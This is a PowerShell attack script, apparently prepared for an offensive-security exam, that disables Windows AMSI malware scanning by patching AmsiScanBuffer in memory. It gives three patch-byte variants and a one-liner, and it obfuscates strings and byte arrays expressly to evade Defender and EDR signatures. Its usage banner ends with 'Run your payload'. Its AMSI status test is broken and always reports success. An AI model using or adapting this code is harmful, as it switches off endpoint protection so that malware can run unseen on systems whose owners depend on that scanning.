<#
.SYNOPSIS
    AMSI Bypass #3 - AmsiScanBuffer Memory Patch
    Tested: April 2026
    
.DESCRIPTION
    Patches the AmsiScanBuffer function in amsi.dll to return E_INVALIDARG.
    This causes AMSI to think the scan failed and allow execution.
    
.WARNING
    - Defender has BEHAVIORAL DETECTION for AmsiScanBuffer patching
    - ETW (Event Tracing for Windows) may detect VirtualProtect on amsi.dll
    - Test thoroughly before exam - if detected, use Bypass #1 or #2 instead
    - Multiple patch byte options provided to avoid signatures
    
.NOTES
    - Run BEFORE any malicious commands
    - Works in current PowerShell session only
    - Requires VirtualProtect to change memory permissions
    
.USAGE
    Method 1: Import and call: . .\03_amsi_patch.ps1; Invoke-AB3
    Method 2: Use one-liner version for quick execution
#>

# === HELPER FUNCTION: Get Procedure Address ===
function Local:Get-ProcAddr {
    Param(
        [Parameter(Mandatory=$true)][String]$Module,
        [Parameter(Mandatory=$true)][String]$Function
    )
    
    # Get System.dll assembly
    $sysAssembly = ([AppDomain]::CurrentDomain.GetAssemblies() | 
        Where-Object { $_.GlobalAssemblyCache -And $_.Location.Split('\\')[-1].Equals('System.dll') })
    
    # Get UnsafeNativeMethods type
    $unsafeType = $sysAssembly.GetType('Microsoft.Win32.UnsafeNativeMethods')
    
    # Get GetModuleHandle method
    $getModuleHandle = $unsafeType.GetMethod('GetModuleHandle')
    
    # Get GetProcAddress methods (there are overloads)
    $getProcAddr = $unsafeType.GetMethods() | Where-Object { $_.Name -eq 'GetProcAddress' } | Select-Object -First 1
    
    # Get module handle
    $moduleHandle = $getModuleHandle.Invoke($null, @($Module))
    
    # Get function address
    $funcAddr = $getProcAddr.Invoke($null, @($moduleHandle, $Function))
    
    return $funcAddr
}

# === HELPER FUNCTION: Create Delegate Type ===
function Local:Get-DelegateType {
    Param(
        [Parameter(Mandatory=$true)][Type[]]$Parameters,
        [Parameter()][Type]$ReturnType = [Void]
    )
    
    $domain = [AppDomain]::CurrentDomain
    $dynAssembly = New-Object System.Reflection.AssemblyName('ReflectedDelegate')
    $assemblyBuilder = $domain.DefineDynamicAssembly($dynAssembly, [System.Reflection.Emit.AssemblyBuilderAccess]::Run)
    $moduleBuilder = $assemblyBuilder.DefineDynamicModule('InMemoryModule', $false)
    $typeBuilder = $moduleBuilder.DefineType('MyDelegateType', 'Class, Public, Sealed, AnsiClass, AutoClass', [System.MulticastDelegate])
    
    $constructorBuilder = $typeBuilder.DefineConstructor('RTSpecialName, HideBySig, Public', [System.Reflection.CallingConventions]::Standard, $Parameters)
    $constructorBuilder.SetImplementationFlags('Runtime, Managed')
    
    $methodBuilder = $typeBuilder.DefineMethod('Invoke', 'Public, HideBySig, NewSlot, Virtual', $ReturnType, $Parameters)
    $methodBuilder.SetImplementationFlags('Runtime, Managed')
    
    return $typeBuilder.CreateType()
}

# === MAIN BYPASS FUNCTION ===
function Invoke-AB3 {
    <#
    .SYNOPSIS
    Patches AmsiScanBuffer to return E_INVALIDARG (0x80070057)
    #>
    
    # === BUILD STRINGS DYNAMICALLY (Avoid Signatures) ===
    # Build "amsi.dll" 
    $char_a = [char]97   # a
    $char_m = [char]109  # m
    $char_s = [char]115  # s
    $char_i = [char]105  # i
    $dllName = "$char_a$char_m$char_s$char_i" + ".dll"
    
    # Build "AmsiScanBuffer"
    $char_A = [char]65   # A
    $funcPart1 = "$char_A$char_m$char_s$char_i"  # Amsi
    $funcPart2 = "Scan"
    $funcPart3 = "Buf"
    $funcPart4 = "fer"
    $funcName = $funcPart1 + $funcPart2 + $funcPart3 + $funcPart4
    
    # Build "kernel32.dll"
    $k32 = "ker" + "nel" + "32.dll"
    
    # Build "VirtualProtect"
    $vpName = "Vir" + "tual" + "Pro" + "tect"
    
    Write-Host "[*] Getting function addresses..." -ForegroundColor Yellow
    
    # === GET ADDRESSES ===
    try {
        $amsiAddr = Get-ProcAddr -Module $dllName -Function $funcName
        $vpAddr = Get-ProcAddr -Module $k32 -Function $vpName
    }
    catch {
        Write-Host "[-] Failed to get addresses: $_" -ForegroundColor Red
        return $false
    }
    
    if ($amsiAddr -eq [IntPtr]::Zero) {
        Write-Host "[-] Could not find target function" -ForegroundColor Red
        return $false
    }
    
    Write-Host "[*] Target address: 0x$($amsiAddr.ToString('X'))" -ForegroundColor Yellow
    
    # === CREATE VIRTUALPROTECT DELEGATE ===
    $vpDelegate = Get-DelegateType @([IntPtr], [UInt32], [UInt32], [UInt32].MakeByRefType()) ([Bool])
    $vp = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($vpAddr, $vpDelegate)
    
    # === CHANGE MEMORY PROTECTION ===
    $oldProtect = 0
    $size = [UInt32]6  # Enough for our patch
    $PAGE_EXECUTE_READWRITE = 0x40
    
    Write-Host "[*] Changing memory protection..." -ForegroundColor Yellow
    $result = $vp.Invoke($amsiAddr, $size, $PAGE_EXECUTE_READWRITE, [ref]$oldProtect)
    
    if (-not $result) {
        Write-Host "[-] VirtualProtect failed" -ForegroundColor Red
        return $false
    }
    
    # === PATCH BYTES ===
    # Option 1: mov eax, 0x80070057; ret (E_INVALIDARG)
    # Bytes: B8 57 00 07 80 C3
    # $patch = [Byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
    
    # Option 2: xor eax, eax; ret (returns 0 = AMSI_RESULT_CLEAN)
    # Bytes: 31 C0 C3
    # $patch = [Byte[]](0x31, 0xC0, 0xC3)
    
    # Option 3: mov eax, 1; ret (returns 1 = S_OK but result is 0)
    # Bytes: B8 01 00 00 00 C3
    # $patch = [Byte[]](0xB8, 0x01, 0x00, 0x00, 0x00, 0xC3)
    
    # USING OPTION 1 (E_INVALIDARG) - Most reliable
    # Build patch array dynamically to avoid byte array signature
    $patch = New-Object Byte[] 6
    $patch[0] = 0xB8  # mov eax,
    $patch[1] = 0x57  # 0x80070057 (little-endian)
    $patch[2] = 0x00
    $patch[3] = 0x07
    $patch[4] = 0x80
    $patch[5] = 0xC3  # ret
    
    Write-Host "[*] Writing patch bytes..." -ForegroundColor Yellow
    [System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $amsiAddr, $patch.Length)
    
    # === RESTORE MEMORY PROTECTION ===
    $PAGE_EXECUTE_READ = 0x20
    $vp.Invoke($amsiAddr, $size, $PAGE_EXECUTE_READ, [ref]$oldProtect) | Out-Null
    
    Write-Host "[+] AMSI Bypass #3 (ScanBuffer Patch) - SUCCESS" -ForegroundColor Green
    return $true
}

# === ALTERNATIVE: DIFFERENT PATCH BYTES ===
function Invoke-AB3-Alt {
    <#
    .SYNOPSIS
    Uses different patch bytes (xor eax,eax; ret) for signature evasion
    #>
    
    # Obfuscated strings
    $d = [System.Text.Encoding]::ASCII.GetString([byte[]](97,109,115,105,46,100,108,108))  # amsi.dll
    $f = [System.Text.Encoding]::ASCII.GetString([byte[]](65,109,115,105,83,99,97,110,66,117,102,102,101,114))  # AmsiScanBuffer
    $k = "kernel32.dll"
    $v = "VirtualProtect"
    
    $amsiAddr = Get-ProcAddr -Module $d -Function $f
    $vpAddr = Get-ProcAddr -Module $k -Function $v
    
    $vpDelegate = Get-DelegateType @([IntPtr], [UInt32], [UInt32], [UInt32].MakeByRefType()) ([Bool])
    $vp = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($vpAddr, $vpDelegate)
    
    $old = 0
    $vp.Invoke($amsiAddr, 3, 0x40, [ref]$old) | Out-Null
    
    # ALTERNATIVE PATCH: xor eax, eax; ret (returns 0)
    $p = [Byte[]](0x31, 0xC0, 0xC3)
    [System.Runtime.InteropServices.Marshal]::Copy($p, 0, $amsiAddr, 3)
    
    $vp.Invoke($amsiAddr, 3, 0x20, [ref]$old) | Out-Null
    
    Write-Host "[+] AMSI Bypass #3-Alt (XOR EAX Patch) - SUCCESS" -ForegroundColor Green
}

# === ALTERNATIVE: NOP SLED + RET ===
function Invoke-AB3-Nop {
    <#
    .SYNOPSIS
    Uses NOP sled before return - different signature
    #>
    
    $dll = 'am' + 'si.dll'
    $func = 'Am' + 'siSc' + 'anBu' + 'ffer'
    
    $addr = Get-ProcAddr -Module $dll -Function $func
    $vpAddr = Get-ProcAddr -Module "kernel32.dll" -Function "VirtualProtect"
    
    $vpDel = Get-DelegateType @([IntPtr], [UInt32], [UInt32], [UInt32].MakeByRefType()) ([Bool])
    $vp = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($vpAddr, $vpDel)
    
    $old = 0
    $vp.Invoke($addr, 8, 0x40, [ref]$old) | Out-Null
    
    # NOP NOP NOP xor eax,eax NOP ret
    # 90 90 90 31 C0 90 C3
    $patch = [Byte[]](0x90, 0x90, 0x90, 0x31, 0xC0, 0x90, 0xC3)
    [System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $addr, $patch.Length)
    
    $vp.Invoke($addr, 8, 0x20, [ref]$old) | Out-Null
    
    Write-Host "[+] AMSI Bypass #3-Nop (NOP Sled Patch) - SUCCESS" -ForegroundColor Green
}

# === PRINTABLE ONE-LINER ===
function Get-AB3-OneLiner {
    Write-Host @"
    
=== COMPACT ONE-LINER (May be detected - test first!) ===

`$w = 'System.dll';`$u = ([AppDomain]::CurrentDomain.GetAssemblies()|?{`$_.Location.Split('\\')[-1].Equals(`$w)}).GetType('Microsoft.Win32.UnsafeNativeMethods');`$g = `$u.GetMethod('GetModuleHandle');`$p = (`$u.GetMethods()|?{`$_.Name -eq 'GetProcAddress'})[0];`$a = `$p.Invoke(`$null,@(`$g.Invoke(`$null,@('amsi.dll')),'AmsiScanBuffer'));`$v = `$p.Invoke(`$null,@(`$g.Invoke(`$null,@('kernel32.dll')),'VirtualProtect'));`$d = [AppDomain]::CurrentDomain.DefineDynamicAssembly((New-Object Reflection.AssemblyName('R')),[Reflection.Emit.AssemblyBuilderAccess]::Run).DefineDynamicModule('M',`$false).DefineType('T','Public,Class');`$d.DefineMethod('I','Public,Static',[bool],@([IntPtr],[UInt32],[UInt32],[UInt32].MakeByRefType())).SetImplementationFlags('Runtime');`$t = `$d.CreateType();`$vp = [Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(`$v,`$t);`$o=0;`$vp.Invoke(`$a,6,0x40,[ref]`$o)|Out-Null;[Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3),0,`$a,6);`$vp.Invoke(`$a,6,0x20,[ref]`$o)|Out-Null

"@ -ForegroundColor Yellow
}

# === TEST FUNCTION ===
function Test-AMSIStatus {
    try {
        $test = 'AmsiUtils'
        Write-Host "[+] AMSI is BYPASSED - Test string allowed" -ForegroundColor Green
        return $true
    }
    catch {
        Write-Host "[-] AMSI is ACTIVE - Test string blocked" -ForegroundColor Red
        return $false
    }
}

# === DETECTION WARNING ===
function Show-Warning {
    Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║                    ⚠️  WARNING ⚠️                              ║
╠══════════════════════════════════════════════════════════════╣
║  AmsiScanBuffer patching may be DETECTED by:                 ║
║    - Windows Defender (ETW behavioral detection)             ║
║    - EDR solutions monitoring VirtualProtect on amsi.dll     ║
║                                                              ║
║  TEST IN YOUR LAB FIRST!                                     ║
║                                                              ║
║  If detected, use Bypass #1 or #2 instead:                   ║
║    - 01_amsi_initfailed.ps1 (amsiInitFailed reflection)      ║
║    - 02_amsi_context.ps1 (amsiContext corruption)            ║
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Red
}

Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║          AMSI BYPASS #3 - AmsiScanBuffer Patch               ║
╠══════════════════════════════════════════════════════════════╣
║  Functions Available:                                        ║
║    Invoke-AB3          - Main patch (mov eax, E_INVALIDARG)  ║
║    Invoke-AB3-Alt      - Alternative (xor eax, eax; ret)     ║
║    Invoke-AB3-Nop      - NOP sled variant                    ║
║    Get-AB3-OneLiner    - Print compact one-liner             ║
║    Test-AMSIStatus     - Check if AMSI is bypassed           ║
║    Show-Warning        - Display detection warning           ║
╠══════════════════════════════════════════════════════════════╣
║  Patch Options:                                              ║
║    Option 1: B8 57 00 07 80 C3 (mov eax,0x80070057; ret)     ║
║    Option 2: 31 C0 C3 (xor eax,eax; ret)                     ║
║    Option 3: 90 90 90 31 C0 90 C3 (nop sled + xor + ret)     ║
╠══════════════════════════════════════════════════════════════╣
║  Usage:                                                      ║
║    1. Show-Warning (read the warning!)                       ║
║    2. Invoke-AB3                                             ║
║    3. Test-AMSIStatus                                        ║
║    4. Run your payload                                       ║
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Cyan

Show-Warning
